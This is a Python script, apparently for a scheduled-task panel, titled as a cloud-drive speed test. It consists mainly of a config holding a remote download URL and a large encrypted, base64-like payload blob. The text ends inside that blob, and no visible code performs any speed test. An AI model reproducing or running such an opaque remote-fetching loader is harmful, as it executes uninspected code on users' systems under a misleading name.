# name: 云盘测速
# cron: 3 3 * * *
import hashlib
import re
import logging
import asyncio
import urllib.request
import platform
import sys
import os
from typing import Tuple, Optional, Dict, Callable, Set
from dataclasses import dataclass, field
from functools import wraps

@dataclass
class Config:
    SCRIPT_NAME: str = "yphd"
    FUNCTION_NAME: str = "main"
    DOWNLOAD_URL: str = "https://raw.giteeusercontent.com/kele2233/but/raw/ma/file"
    REPO: str = "Aellyt/kele"
    SCRIPT_FILE: str = "云盘测速.py"
    SRC_HASH: str = "c64676d60863431c"
    CODE_PAYLOADS: Dict[str, str] = field(default_factory=lambda: {
        "3.0": "fChSVFBhY2tAUkQyAQAATGwUojDyLgZlsibnLU79Q+B6VzBuZXNBejkzWmlNUkRaS0ZDem1IdDIvWWZwdUtjOTI5M1RBNGZabCtvaE1odWhSSmdiL3liT0RPSS9mN0swRm1xeDFaOEkvdERqeVVpYWpQZmkwWjZFM0g1Wk1KWTZKemVwbGhjMWM4MFVTbDM4ZkZ4bUJReklldjhuMHBTVDVCOEE3YXNWWUxISWFsdWVDSzEzVEo1VndDZTR2Zmp0UnJHYUh3MHhKTWlaZUdGdGJ5TEdFMTZGay9wRXIrYUtRVmhtQjZSOVRmU2xLd0tLZjlRa2M3ek9RdjhxLzZXa3YwbGhvaTV4aVVUeUU5NUdpRkRnMFo2MkpacnZRYmZ6Z08rNjFNdUtQZ2VONzE1YUFNbWRSWmJyUncrTHJwOHhpYmhYbVhaekJkQStzajc0RDJoM1YzeXlmMEVwTS95enp6THJPYWNVeTB5RmhCTG83QVhqcmExVWtkYnNBOXFPd29NWnZ6OHJDbm1Oc241YklHZ1pzNDRUWWc3WG5USzl3NXl1LzFOSG1zVU1NVFhTQkFmdnlzZGNCeE9IcVo0U0hiV2g0bHNxVENIMTFXYmhKTW1pcFpOU3hoc0FweXVKRGNDVEFxbTdHbUpKRnpnaXZ0RlVveDJMUTMxaG5UZXdjbWZrdm4wRzVhTE5Va2FJdHRtWFB3MW5oczFtays1THNTMHZGVEhhdUNnR0x5azNtM1JUb0FXaXZNQkpzb3ZkSjI1emN2YU1ZbmhCUkxyTW9kUVhaV1BZYi9hUWpjQjRWVnFqeS92WGxyUVhzd3FyVVZjYmlHUE55dE42OVUzM1JoYTlaMllDT0tIbThVV0lnMUlickM0Q0MxUzFQbkVUWFpHeThMekdGdXl5RUU1T3dhVEJGdkhOandHdkxJSkdpNjZ1VVpGNFBpSTVtU3Z1QUVyRmp4NmFXcGkrc3Z3cFZZRFNueDNaN20rZm10OGFTZFRIaUdycU9rajBDdjMxVU5xMmpTT1Vhd0xSTmkzMFNqTkdhSmlrM20weWZ2SVVtYVpydkpjdFN3RTdmci9BbHBkeERGKzdnUWtjZm9vbitrWnZPbjZxY1RHKzhiSkkxb0hYcXlOQlpsMFFKUEtIOW1xby9XWG1NaU1VVzEvZUpGbWVQYk9lNTMvZ2RWekVEZVBJMWpMRDNZczVjYWhaL29GQ0ZFMlM5K0dReCtvVUNPdzNiOXBleVNPclVuVithcFkrVVVVajZubkNidXpwbnprRFI5UjVEanpaV2lnaFFZVVdSVVVrS0t4RFVXSm1MbGpuNmlWK1d1b1ZYYTZrTzNLMWFXMGlnREl0NTJQTExmc0NjRkVDT2cxelQvSW1iRzc0QUR6ZDhmbHNmQmR2T0VEa2dyek04bE1Qd0FnSUFEaHBoV0c1bWZDT1RaclFnU1ZERVBJajN6UG9JcEZSSUxtejdUdjVDc25Vbi8wbEpQVE5MdU9TMGM1YWFXMXhsejZTS3pKb1I3WjNXM05VY1JaVVdqaXBqbVRkQ05SUkI0N3VWV1RlNmdFb1ZMamU4cXBGQzBBNlc2cy9QOXd2RURGU3lERHFHSEk1ZTZUYnlhdGlQZWlidVNodlplR2RYTm4xdHBZK1prSE5Kc29VbEFQVUYyRHpia2NROHN5cDE2em9SQnpNLzhjcm00K2pvZzd1dlVrYk9iWEJuSGZ2bmNNRGVjOE5mNzNZSXJsWFpBVjRwYnVidndYRnpUTFR4UnFTV05KdUhKNzJIU29mNVdlZUI5dEtmckluRHFoZDVGOHRSaDBaYXloM0lrMDhyWkM3VlNFTHlpYU5rcEJDOEpNQ2pRNk9xNkViU2F5ZGNPR05rNGR2ckNZSU0xSFpPODdqSWRSM1FYY3FCdUk2c2Z6VjlxSzFIdXYyZ0Q3ZmRMbnkyTzlrdFVPbUFTRWRZbzRZb1MvL01zUytJaEUyYjhlRXB0NmJpa3hxN2RDcjJJaWxYTSs3eit2K2kraGZkWDhFb2Z0NlczK1pBSkVSZHl5NjdBNW90ZytSL0JKNEJsRjF1VkVvcEY3VjRZSWpReDVkSldnamRoZGFCYnFTZlR1a0FrSS80bU9CT0lCSWlxWVFiMVFaNi9xVXViajd0VUl2d28xWUNYMTJKakNlOUJBN24xODc5elUwWUwxUGtuUFVsWlJSTVFyOVRON1RtYWNid0xCRGp4dDBQZnpLTlE3Z3lDVklZeXdNYVU0V2xicDR0OXViRC83WXZuVTNjUEs2eU5xVWprcTRrek1MMDN2bU8wbWhwN0hlWXBOOEZrVnhkS0V2bmg1dXlwZkx4TndPZExUZ3V1MmhFMm5tdXR4NU9FaHJBWUNHRWxJeld1ZTBXdjR6VGlkOUlHVjBLdVUzd2xManZ4WnlrQkdhWEsrWG5mRUdiV3F4Z0RWcjR1cDBMc3hvVDRiRU5CZDdKb252NzVQMmpSMVlvUGIrK3VoRUxoZ1A5S21zaXFCRXZzVG9RVkZWeFBYZ0FFSk5Da3YzZU9TL0IxTzFZcWt4UTlub1pVaGFia1pYNkJ1a01XMU9uak9iVE5rb0xzSzd4aUpObWF4V1dtWDAvVEs3QUF1TzllalVYOUZOVGNTcGJ2b2gzV21ldHlaeCtqWU4yQ3FuajQ3RTR2SHNDdi9VSFd2S05xN0NwcGhaS1FRajczWmNIS0JkREY4eXVIVmZMa1VyVTdUY0UxbkdEdEh4a1QvZUc4dytsTFJ6QXQxcGdtL3ZOcE41UlVKQkc4VVNXbHlzSGw1NEI1YXVCOGhVS29lVStVWG9EYkN1SFNJYkYrSkVBOHUxWXo4cGhXTDMwbUdhWjZsVFp1dGF3VXpLL1V3R0VXZjVLVE9SU3J1ZHZweGltQVVOWDZKTDd1bWc4cVZ6aUIvOGhPZDExTzMzSkV1TWFvQnV3MVZKODVHeFdWUTR4VnovRGEvUnlEaXNZeGJGT1h0NGdid3Qybmlqc0M2T3VQeVVFRTJxMlZIT3oxVVdIclRTVXcvWHlyY01la0twRTN6dGdFQkJpTlY3N3NkZHp5eDhpUmNJOHlGUkJkTkFJT1hWYWJIU2ZCOG9vY0YrS3Z6cmJFbkpxbXA4TnRIOXpmMWU3TEdtYlQ0bXJ6T01iUWE1NDlWbnhqdDdrbW5hTHV0MFpWc2hBZUxnWmphcnZ5SlNIS0JhMTVBcHZXcWVQT2NzMXV3Mit3Zy8wYXE2WHRQUkMyd0h6Vkh1U0t6S1dkcE43YjBicE41dXE5NlFmSU0vSEZjT0FHS0R3Vk5mU3V6VWdOcUVhekQ0S3V5WjBBQWJldmVvalIyNWltTHFqTU1PRmpSR2dYK2VIdVZDbnJUNGkwMTJGU1Y3SHlORi9oZUZRU3RyUGxTdTZETXBnUGNjZmVXUmkxSFdkRlVqVzVleHlZZFRvVkZPeis4QTBTVVk3OWlMVyszQk5DeXg0dG9ENjdGVUlKODdWd0MyQ1BwUVdqLyt4a2NGRDhEU3pQV3ZwUXdMZ0NrM2xCSjh0N3l2TjNoZDZBaW9LUy9PN2RHMTV6UWM0bnJnNG03N3pOejg5NFRGV2tzaHJiTVgreU1mQkhxL2NHS0wzQkRwTmFVcndpdW5yL2JZYnYyQ281T0gzMUxJWW5adGp2SHhROURERFEwa0p2b09pUXlkWEdrTGhuQVVRTDF0bWZsRFhLTkJ0NlFFL2dHRXd1T2k3TExDbnV1M3k0TUg3bm5JSHZYcTU4Vzc0Yzl3dVpxd1ZQUEFGUVB4U0hHMVdpS2U1VjZvVHc1cFlKbnBMclo5NTlMcUdRT1NYWC9IT0t5ZWpoVXFucFRUZm1UbnBydlBuZjByaFJSUGhlTWJBRlRFZFFmUzRRNnp5QkpuaDkramtuSjA2MHlqOGQvT3RTNmQwTTR0N0cyaXdEaDNRNndpb2tNZDRlWVJNeXZTcnIxaXZJQ1lhYXFRQkZCeTcxNlNHenJCZC9XNFRLc0lDMGlXYk1nN0NacTZ6TTNEQmlOSGJHUVV2V1JxNlBldXI3aHRUeUhFYm82L1VTSUhqZXNqdlJyZ09DZ3RGdVJuMXJtc3Y1bFBwbVFMclhpTkxMTXFtOFFkZWRWNTdheERqaW9jblRCenZnejRIamZqRVFZdXRHeVc3SVVKMmNXM0RLaUh2L0JaOVBFU1VtU2RDVkYxdUYzZy82a0QxZzJZV1dXeEJlLzE3SHFRUXpNYW1zSS8vWHU1a2E2dkttQmhmc2Radk1Nbnd0T3lIRkNqQ3NtMUJwL0JPL0JsemdRTlNsbHlwUUxLZUJSK1NUUk1ud1djellWdXhGUmh3V3E5azZ1WnJTOGFZeEtSVVZIK1hxY2lUWXlaRGdRREVNTWV6Z0pnYTVJVHNSVktuQ1htZTVpSDY1L2EwMEZoaWNJbjBXWmQ4OG4vT0VwYlhhWG1EOVRSYUQxVy9Za3k2di9lWlNWdVI1dWd0dWd0TVhNVzJuNmtReHFkVWRxbk9ZMW5MbjMwUzJYMFlHc05COVhtT0V4MW9lQ3NxUGVNMDFLeU5OajZiL1czL3N6YTBUV05mclRtS2prY0ZXVmgwUXY4aGFvVFJ1MlBiaGJOZmFiM1F6SDdZNjFnaFZlWEMxMnJWZ0tZc1R2WDN5OG1ZeHk1S25udWs1WFAwNG1KWUVpSTVhUW5GVUpyKzI2UWNZaGpoZHJUcUg3VU5GaVFsU296Smt0OTEvSGY0R0Q2KzVBVzhrMGUva2VkYlhqeklDWlBnL0VBT3VoRVdLMVZMRXlNdFJsTmk3SHBoNXRJVWdFQ01CU1daMzIxMU03UkxGT3pOZVpURTcwRDFFWUhKZldiWUxtVndtaVNja29MQW8rNUdQNmRJZG95VnUwcTM1eEJjeUkwOGE4aitxUGcrT2g2WndZV05qdkgwZGY1NlYvOHZkVG9SK2pwZUJNYU1WVE0rNnQxbW0ydy9RbFpscVpzd2FiVWs1a2phL0l5VG9kSkxrM3lJdEdMaUVoYTVjdWtGMVJTbWdsbFh1cnpvazFuWUVkdmtBaTdCT1ZyNndmWTFyd25PWFJzVUtCaGpmYzBCeTlnNHQyVWdtSDRQZHRrc0lSck5RNGlaTGZIZXgxYUEwalFIMDBUS3NxSjJsdEd3Qk9KV2xMei9ZMDVFQ3ExaWdUQWhCQ2ZoZWRhT1ZMNm1hOWJvY3hXUFR3NmwvZEpSN2k2a0lWek9iZjJUQkJrVFdVN21wSEJQenMvWHVYdUlRcGZUYmdkODM2RzJUVEtUVjVNd1d4ODh0YXQxZjkrWGpkWmc1bS9yN05VSGQ1L0pRa0UwRUNoTXdvb2s3dUZZcFlnVGMwMHc2bG1NQkdka2dEb2ZENS9kbnV4ZTlpT0ViN0FQdmw4MUFDQzkrRFMweTU0ZHp1MTZEL0xpSkQ2SmVWRlRpVEdVZmFYZXA4cklrd2QwN1M0MmVINlliSGwxSzFDckRUK0NEVkp3QzlGNVFMd2NTZXF4WnUwK0FyY3JBcFhWdXNKbEJ3MEhZU0VhUmdOalJ6WUZuZkpnRE8xcjhVZVY4d0dkUGpBZW0vK2NRZHBablZRUHJqRTEvRzNiQ0JndUhHYzNLeHhjWlhndHp5MWpxZTNuTGJ6RjdrRnJwVm4yME4wWEhia0QyWjE3aDR5T2wzczdCMlV1b0FHaFh0YkxaTVU4REt2VHoxdmFzSUxYdE04djhuRWUwK0ZwcTlZUjV4cXdYMWl0dWRsMndmS1NEU0ZUUkd2SVV6TXhIeElmNWptVjBGNGxRSlFJeThrK2lIV3F4bWFad0dCSWllR1ZabDF4V1RNeXFSL2JwVUFhV0FpTmg3WUZNeVNMcmVQRGFnT3RVRExIbnhYa1IvK0R5VUg2NUYwTjVHNTdodElUUkNIby9rV3U0TTh1K2lSdmRpRU9nVDNYUG8zdnZOZ3dRSFQxUHAzTkRsb0VNOU9VRUZ6ODBSeUFZSUp6RTdwMmZ0R2NLMGVJNmNlb282eVNjU2FWYjZVZVcwSDNtb3VwMU00R2ExUlFmS2hOWVVJdHdyL1BkUEh6aWczdzJObkxFOHZsc2hRL0VyelRIVDRRN3BFWG4wVitoRW1GWjNmdWI4Wjg0REdjNEtnMVozYWd6QmNPNVgvWGRKWUFDUVFoY2hXNU52STRWQTJpTGhNd2kzUVRjTVRVbk9aY0sweFZZZ2lwRXhZbGhoMG1wMUpsZE1rVnNRWC85RllMTVdYdjZZeEtFN0pQOWtKeVJXSFFMTjQzS3lPaE5hL21KREQ5TGdPaFBRNGxiK0dxTlUxaUUvY1paVXVkcjFzbDFXVjBSeDZRRUdMYk1UZ1dqSWFuak93c0RZL2JwdDlndUpac050U2tOT05sZzFyZitJMVVqSm5kRUdBT1R2b244dGg4UDk2WHJqeWhYd1VaWVB0dE13ZjIrWW1udlY4dVBGODRLbzlYSFFBOGZaVjV3dEcwSnhDeEFUM0VQcUZqWFBvUC93VzB1elVJRFlsU2l0d0xnS1FIWU5hN1lhQ0EzQ3hjVW10T0dXSXJGMTZJQVB4aDFTQ201QzVRSVVqaTlTbkFuTzl3R0xxaUZobXZoLzRRa1Erbk5QTlgvVUx3eGpCdjdRSmQ3MmdJL1VsM3puZ05UQkUvTm91TFAvaTNpbW9qa3UwRXY4ZmRWTTZ6bGdwTG9rbVNnMmc5YTdYQWdrQjRyQ1crVFk3WWlaV3hMa01naEFua050ZFBHLyttRElQcGZBNDF3ZG1WYS92UjEycEgrRms3R0RCaHdocFhJcHovd2VJQVBSUDlibjdOVVcyL1VBTmxZMWNmdTRIZzRpcWJnQm1Ba0lvSFNJUHM1YThteEN4a1JzZ0pQQzlPdGNhQi8wNTNBVXBLeWtVOVpVRWUzT1Y2SUt1NnM4YnBJQjJQMGZ0QlRSVnJtd1Z3RDhxK09WMmJUTENyQlVkN0tyY3FSVTg3VjR0REpudXJ6ZWwvZzg5YXRkTVN4WHVaZmtaRmlEZVR3ZE9Dd01JUTMvWEdLM2UwYW5QU05ETk1QSmYzOEhkU0djcFVhYy9hOWcrNmhBRkE0K0hpWTZjb1BVV0JsWGZ6dVVydHdnOEROejdvZHpYN0Jha3JqZkNrWXdkTDNYalRlRVNQRHNSaUVNQWRYd256MlplMVZhaHpCVVkvV3hSOE9velIwSCtIVUhxblBYTFV0OThRaFRrZjl1alJCSU51WDNtdWVEam1WK3BXbGc3cVpLNGFrWDV5Rzg2clVwZWkyRWZ0WkZZNDFsenJQcVJPWmd4QUMrRk9EY0xDMW00Z1hsa254VDNnRjJLTk9FTHdkZ3A1QU1FSXdJV0YrVWRyNEFUSjNORnJNWld1cWE1eUhBK2RYdFRhWDhvN0N4dlRlRjFsQ0hjaFJlb24vOFg0aTgya0d3N2cvUzRCK1VJMzRYNVUxazFqRG9XSFQyc1F0QVZvamNJcU5DajZSaEZxaWE2b0krVEs5OVlGeEZtOEtQekxjNytabWxCajkrOWtlbDN0MFF3c2NSNUQrRGpSSnoreXFybWxLK1dHRHdtc2t2UEM1OTJKV0g2OStJWkw3UTdZNFQzeTZsSXlKclVqM1dMQUExb3JtUmVqdllqTGZIMkd4c29NR3hkdUVUU3lBK2R3b0Y3Tlo4amJTU29mNUFtUWZLTkJXMWlxWEdkTG9sOHZ1Y0dWNU1sTUVZVFRZVlRuenAwRVgycExGTjhhSE5iY1hJTDhXNndXTkxWZklsSUI5RWt3VU5OLytRVTFFRWQrN2VmRE9TeG5lQWR3Zk9wUkpFcXdiakkvWlVreXMvOVp3bkhEQ2ovVG5aUHhXRXNLei9NUHYvYzBPQ2crWTFOZ2o3UWR3NGg1QVNyL0JEUmJZY2tZQmpDM2RRaFVHSWVtMXpxSjI4MkdPTTVpc3lZZ3NUSEtBakM1eW1XWVB0RDFXY2ZqQU4vT0hPY2pRclZCM1g5R1JRLzJrUjAvcXNPd3BmREVlZWg4SmJwc0JGKzg0SkdXV0ZOeU5jWVNTT08zQTF3czhFUDZIcFZNSEVuV2RuVm1jck1iSFN2aVR6bS9ET01PYnR2UHBtWlhLa3UwVDgvdkdDTzlPQXlWaFp5UlVyQmtXNk1TNkU1c2xpVEFVVWhFL1NQdzhYQnhVSFpZZ0piTUZ2RkRzcGpKa1k5VGtMZWFwdWNZcXR4L2x0RUtTU0dseG1qcVRSclVtdFhvZ01uckNFTFRRa3RoY29lOGt6NG5xNEtLYjAyRlZBc3QrckhHRG9vamdZWHR3WXpyM3VxZEgyeWJnRHM5bzQ5Y2VLNnJsV1JTWjk2L0xGUERiNjZ1WUR5K3d1NG5LQzhJNTJpSHlaN1FyYVdRWEFGTmYzc0lqb3IralZUa2dSdmxkR21kS25IZ1JIVlBQZnlZRVpSYi9rTjNKK1c1VmVJTDlndUlqWDBxdVVwNEhBLzAyMHQzMUpCdmdiL1A0Vmd6L1c3aU00RW1xS2FjQXFIWFl4bUJaK2NXUkFoTnVTcTgxSW9lOGRMVmIzTlljSkhYdU1ESDV6Ym41cktRekdPY3kyOGp0TXJNVk41UnlxbjZWVjh1N1N4N3A1U1pGRmZjNGtTODU0ZlZhWTVkNm81TTJ3ZVhMd05aKzFzS0w5clQ1TDgxV1pKV3E3OGhKeDlxY3VXTmRSc2lIaW1yQ29yT1VEclB5YzBjOXVzdHhqZEF6ZW5Ia1VFaXh2WWl4SkQ4V2lsWTVSVW1SaGZNYjFjYVJrYmRXL0pkcVVmV1dSU3R4T1NMNGhWYXZmNlNlMHhCbWozOGljQk9oUkh3QTkxU0xkb1E0OC9YN1NqMFNnSE41emp0N2d1RXRlZEFTSkFGSlJkY3pXZ2NGbjBkcGg3Q1RlYis2aCtDeU9qbDNKK3VHTm5FWU90OEF2TE5Mc2Z0bjBVVFkyRlZRQVZkbGdNcmxiQlV1RnkzRVYvUFRRaHlxa01jcjFtZDErYWI1N3NvUGkvSERTdktXMjRMOVhMR0NCREpBSTlpdE40RXBYUWdRNCtaaGkwNWdNVFNFMDJNUDI2VlJXdlVjNmZJQ0k2TkliMDFTWGE4TGF1S1c0UlhwUjB2VHdFSmw3dkdFaWc3ZnJRYXdRRnVnTkRkaHVlYjNUWnhaanhKSzc5ZlBDd214RlV1R1VxUUx1VWpQWTNSWVNTSXBGaEJxWm5MRVdDNnAyTmZYc1pxUmhwRUVJWTJNTHRFNU1PMys5ZzNKVmVHWmtCTFZvVDhpR1J2a3BrbVIvM0hqK0EyUlQzRFhOQ2FXK1d3cWhPbDVRUmV2WjlVUndqQlIwN2ttV1JPWnpHaldqY0RqdUpkL25nRlZuL1ZwNW11WHV2ckZpRXhYdmtZNnZ0NkhlZkVNamh1UTQwTEJLNG11K3lhVHJmYTczbDdDNFdncExua0owTmVNQUZaNmd1b3NQeHY4RHZvQTA0RmMzMFVTSzBkYWg3ZmRWb3NSeXFOQmcrWEJYMWVxNzRwaGwvT1ZmR3MxK2VLdkNVQ3RvM01wMGc3SHZNSEtXbkxWUzJOTHNBeENNU1dNZUM4ZUxvSzJCQmFKbXN3Rm9RY2cwUTE0QUVRblkyaXViSmFyYmJKRkNzUmErZ2lGSXloYXQyWHdoMWNtQmN6b1BZUkp3MjY2L2RzOXVyOTRMcWFBeC8wLzVoRW92eDhsZER4QkRVdHNxTjZtckVHSVBxak9MRlIremJJL3JQUnlmbVFCdE05L0xjOEtyN09weXdjclRsRExRN0FuVk1CdFMwWFA5S0lYS01HYjFwb2Z5S1lnZ0xqREF4N0ZiRld1SDd4aVVNUjZoanJZVmFldEoyTmJrWEVHa0h4SUw2L0V1QlkzVDd4UVVTNmdaVzZxZXVrWHdNWndNZFhuRzRFVjNac3BmdE5jT1h4aFFOUUI4bXhqTXdXb0N1UkR1SWJxWlkvYnRxdWZsMGtQRnRxOEVBa0x2SFJxUFduNWhTVWVoZHJDQnZQUGNtaDJYckgwclNySkpWa09mVDNNbDd6bldaUUhDMjd6UE5PYlpNeGdsZW9lRXg2SjZlU1VoaTUxem40N2JpTEZUdmw3TWhaT0RMZHVLTVpOSFZMcDdzSWJFeFVPTm1aZXBRb0xiK1BSbkkxMTJyK3dLbS9BY3o1NzdabDhrcEJ2L2FXS2pOVTc3ajlTSExJSkdvamFCYVJLakRFMEZDamxSZ3UzSUF6NGFUUkJOTXZTT3RCYUlHYTYyaE0zV2hlOGNVVGNtdXVFQUxia0Q1aEp4MkZ0RUtqTjFwaWptajkxaTJJYTJxbkR0cnd4UXEyRjNvYzB3V282MUsySW1uczUvbzdXWWVvZXZ3TmpFd2xLMjZGKzFJQzRkREdSZ25hTm1KbC9rSWpZRXJRMXhVcmdNdmduU09KNUVwZXFPVnZmdTRQb3UrVUEyckFNdE5XOHBmTnBmVy9ROTFiTVlIak9VVWJPdVZnZVVlV3o4WTNqRkpvSmVRVHl1NjV3eGxTZE16MGJiT1dPenhsa2FCNzdTK1cydUN4aGdPUlpqbTNaSUpUUXlTWVJrQUFOMmZEK0F4ZkhqU3Y2ejloazJBc3FjY05JcjAyOFZLNXE4MTJNdWxQUUN1bzg2R0EyUkxTaDM3K2hCTVFVeUJaTnVvWk9yTGNvMG45TFJsRHI1dEhmN3JBYWk5NWdIYVJUa2pxY2tEcFVnRlNYSW8xc2hWUDFsS0w2aEJMMWhzaStXWnYvNUVlZS9HTGdvSndYRGRkUHQyQmM1TFVLbjgyOVlVS0NvZHlFN1RJNEVXUUx4dWhtNG93ckdRSWVlWmlmbElZUFVlK25HRUhUN3BoS2o5cGRHdzQ2aktQak1pMWlkNWNwMFREMmxpZ3crMEt0bWp3Q1FyTHA1VENvUFNBeElEcEZOSGc3RHZyRzRrb3NXeGF5WTYvNjRvMHVGbkhqT0pNZ2I1bHY4VjZlbG5KV3dCZlNHMTY4TXNKanloS2NTM2tsZnE4VW1FVGM4MUExMHhxNVRNQ21ndWN3TXdyd3cwN2QvSWVtUHNLMlJUZVpyYW5EUjJ5eFhTWVFGNXBXbEV4eURTbzAweWdJZEEwODFNVEVLWTRFNmR4dE9nT0FsSUNXeTBnZ3J2alFXMjh5ODkzMU1TYXo5UDF2Y2dBbklKd2REdXNLcDNyZndlVjZURnREaWtFQ2dma2pzUXlOclNTeU9pcE44NXVDRzhaaThIOW1RMjZPdnpxblVsN2lUWWUvU2RFakxqc3hkNWgvTkZ4Q1BxbnNVR0cvRTFOak1CNlIrTW9JL2REYkE5OERoRVZ0bXE3UlljMmh4SWxTNjJKN2dHNzZxdEtCcFlTMnE4SzVDUWNNSVpLRjl3bWxNUXdTQjArWWNrVUJMQzl2YzA4ZTZBdElpOE44L2xIK2hFb0ltMm9CVUJrQ202c3JXekhKTGNraVFaWEZpS3F3U1ppRVNVMGVjcmx1Z0NKak16SUZVSVNxN1c2SkVESm8vKzVDK2R3ZGZjQVY1WEIyd1ViaStuY1dMb3lTb01BcHZ0Q1dNK1k5UjZTTE5KSTVDQ2JlVDQ3aFVGSmc4KzM3YVduOUZBN3BaMFBuU2thbnQ1RUpsYVJia2NJaGZiaGdxM05EdUJGQi95bEJSenJHNllIOVpSTXhUbE9LRjRWcndWTjIveUl0KytJeDkrYU5XR3NLL0sxdVJNOXB1Y09LVU1aZHdMaGZvMkNxVnkvUG5CLzE0dWp4aktsb2cySGU2OGlUTzIwb01vemppdFRsNzJaY2RZYnI3RndyZmM2MEZpV1JrVjRPbjVzZ25KYXBQdlMzdjBOZDl6T0VuL2VUOEpKcjZ5V0pFMkttOWVFazJRbFpYQTkvTUtxelQ5N2NrK0kyd0NvOVRrU3B6ekFlTG1VNlZBL25CSFpxY1gzVkI4YnNXaUJpTFlHNUxsdjZ0YmVqWGM4R3F1b1d5OWtOZTk2eklPSlBQWnVsb0hLOGpVTU9PNUZGK01MRzVRRjNWeUtoTGRUS0VwREVMaHhyeURNT2hCZm40STh1OHZXWmMyTFd0eVpObnB4TEViS2g0MUhQL3FhVk1RQnRHbHhUVlljZzNsUUllR2lTb0FtZEJ6N3FqYzdtK2s5OEU4TGdSKzgvNTY1dHQzT3ZRdW9MaGdPOXcrbWJPVXdIWGdhanhXT0czdk9rRGZEQWZKbG1VQkI0RVJaT1ZzOEg2R1RISWhnM29NTkxnSE40NksyQjhiZXVsMmF0REwrTHhmdTNUaXRmLytMUU9xMEFLbUlpZStwQitlcWJxaUltMjUzODlaVThQUXRpZjdBb0Q3a3V6U0VENE5DU3puSzJlZFhuZUEzVWN2SlNYSDJacldxbFlySnJyN3hueHZNdEhIK1ByTmFKNzNkcXUxb0Z2cnNBdzdiRlNjczhWR0tXaDd5bmdFZElqT2ZPelhtV1hjNlpOTU1HS2tQNEJMNnZDVEZKczNJbVErT0hCOEpWTnpaVWxMK2VHcThzRS82UXF1Y3J3YWlEYmRFS2Z4VWVmWDhpK0E3cFhtMWxKUzNzSzExZC9sMWtXbzZyU0I5Z2dkVGgwaFRaN1lRN2FuZUtVQXJLYmJEaUdjekk1Z2JpMXhiWWpYQ2Q0UURhR1NBUk1YeHY3TTZkd1lvNmd0RWVIUEZCQlZOb3ltSmJacXVMdnJ1WTJ0WFZwM3ErNGszVUNGNWIwTXd5VUZuQUpBeWFleit3dDAwb0tlUEZNQzFhTDZUbVZtU3VaZUNqMDh1RDRnUWpNTDBFTlR1Z0h1SHpIMFNZMmJUcmRhYkdRSGFrOWFid3ZUcXIyd3FyRy9PcUhrNGtrbjFGbmVtSFdsVE14NVNsVzBJRnV6djhpb2wxUHJqeW80UU1BNVZWS3Jpa3VIaXV5N2doMkJWNVl1WXRNV1VNMFFnc0xWQmt0STZKK1loKzhDQXc2ck9ZQnFCOVh1Ni9ienFyenUyMEE5TG9iRlVBL1phZ2pRUEpXK1IxZmI2MnZRN3RIakx5WWRyUGgyeFUxSUNpSis5WUZ6dzJFK0JwK3hnNnMwdlM0ajVTeXUvZk9FaWxaUE0rejhLdWZuNG4vajFyTHBENGJqdkZ0aU9yMWdLN0R1ZnJ5dkVLNHRkcGJvbDgrc2RMaUk1WlpSbEpwcGhLRDhnVXV0ZEVpcnYzNkFKbGtiR2w3RzdOUXNnVG95K1BCazdiOXlKeDVDVDNoLzUyUHU0WlNmVExVNWNCeUxjV25xbHZKSlFMcS9TNEFIa2lHSDRPTWpvZlpuMC9FVENLeVRjZmMzc2VKSTR1ZldyRGRIWU9IT0dzOWlhdFZ6c2M4OVFsWnpXbGhMbnZZQVB3U1NPQWVwNWtBbnNzQURmSytVdHFLbVFmQUpjRXBoeStFdi9YcnlYUzF2Rnk2dkgyUFZvRGYycFlHSXp4Rkk1VUh4SjdjVVkvdXdIZWltWkFGeVZzb2hRSkYxR3AxTkZyZS91eUFvVVRPbFhyd2p3dUh0Q2Y4QVVaYk1mZ0g3c29QdzlON0NxL1hJL1Zwd1o2RlQ0cmFrNG9vQktSVmszSkpMTDFHaTdoNkRWbGtUdEgyZnhWajNBMVJmU2pucmtEbG5FS2lhdGlVSy9qZXpySEdjdGprUG1NcFM4SWI4aUIrME8vS3JFMEZrN3Naa2lDMU5Scnl2dlNkd1hZNVhCZDhCbzhwTERnZ3RrcHRPdFVRQTRWL0h0NW1iZHV5M3JuVU0wbUNuS3d0a3JTcHhlYi9iN3pHTkxCckNmTmhZM2c3c1dPbGN4a3o3WWllM2UwNE8xYjRoMjg2RDg0ZEVkSDNQdThiSXpWZDJObytiL3hqMTdyRFhOMnhDR1NSWmwwUHk0RCtsaDBmVW5PbTRlZld6NlpMMUpwUllhaURpKzR6bS8zalFXSThyZXNaSVZScVJDMEV3ZjR1UWp4SHJTd1VyV1N6OTZJbEdsUXR1WjlHK0FTVXplcnlvWHJqMWltWDRvNWw5V1FHOFU0eWx0Y2kva21SWHhqeEZEa1JCYjRFR2l6ckNNdHo5S2pBbmNIY1JZVFMya1QxZVE5YUxDSy9JMmRZWWl0cU8yK1RaUmtySVRhVjFXLzVqRlR3K2g3QmczL1RNNFFOdzNtRURQemw3UnJ3RHF4VUF4ZC9tVmFHeEFOUUxmUzZpWTVSWWpJTy9QQS9zNU9XcTIwOGNKbXZQeHFmTXVQbEhmdTVxWnpSZW5wRG9JTE4vVThGOXdmcDFOeHFtOGxjSmZMaS81c1R4aUliNUlpOEh4dWF5ZHdPODJabG9EVEdST0pTWFBLS25LRS9Tcml4ZjBSQjV4by9PeldndjJlUmk0YTZiZis3cTBzdGdBSFZSaUZtaDlLR2psUlRpRDcxVjJWZVVMaE0xT0gzUUt1MG1VOTk0WkZHd2YrYzBhZ2hOVndVT0l5V2RadmEwZDFzbVBQR2lXNllRVHFhZnNHbU5OU0I3RTRXVTJFWEV4ZEoxSlBYZlJMN2dBam13SHd6QXJvSUxBUWMvQklvS3BxdUxpZW16UXhQQktMMkxFWEdVendDZmMxYUZOQ3crYU5TZURPUXFZdWZ4cU95dW5yRmxEYWN4eU5wdkUwQzNBTkN2Y1czS0J1NHlFWFB0clFIVERnbFVEdkdTL2N1dStqSENWR2RBT1lZN2tLdjRDZndnenFmZEJRM0Z4ZkQ4SEViRDlveUJKWHQ1eGswZStxV2M5VEw0b1ROUGxKZGh5S0xYNGIwZXlWaWJjbS9iQm9ZRzBaWjJ1UjZ4bStNcFRNdWtFSEJvK1AvVmNWZjU1RzQ4amUxRWJ2ZlQrNklmN2NQb3JYbGFhdVlMQTRvR0ZkMzVOZ1ArZWhJN1RlS0ZLa0J5ellEdStDdldvbTdGQ092UDBhdmdITkFsZ1BjV3ZPU2F4UEMrN1VPZEE0WUREUmtGTEduVFR6Y2toUjEzczVrV1VjclVTbUZNWFlBZW5ocXRCZmFoVlYzZzJZanBzeXgyWHRKRm5pOFNRb3ZweEF4RHNraUxSV3RGbTh3cTJqNTFLck5vTDMvQWl6TVA2enpNT0RITkIzTUVVTWxWT1lxT0FhTldBcTNtNE8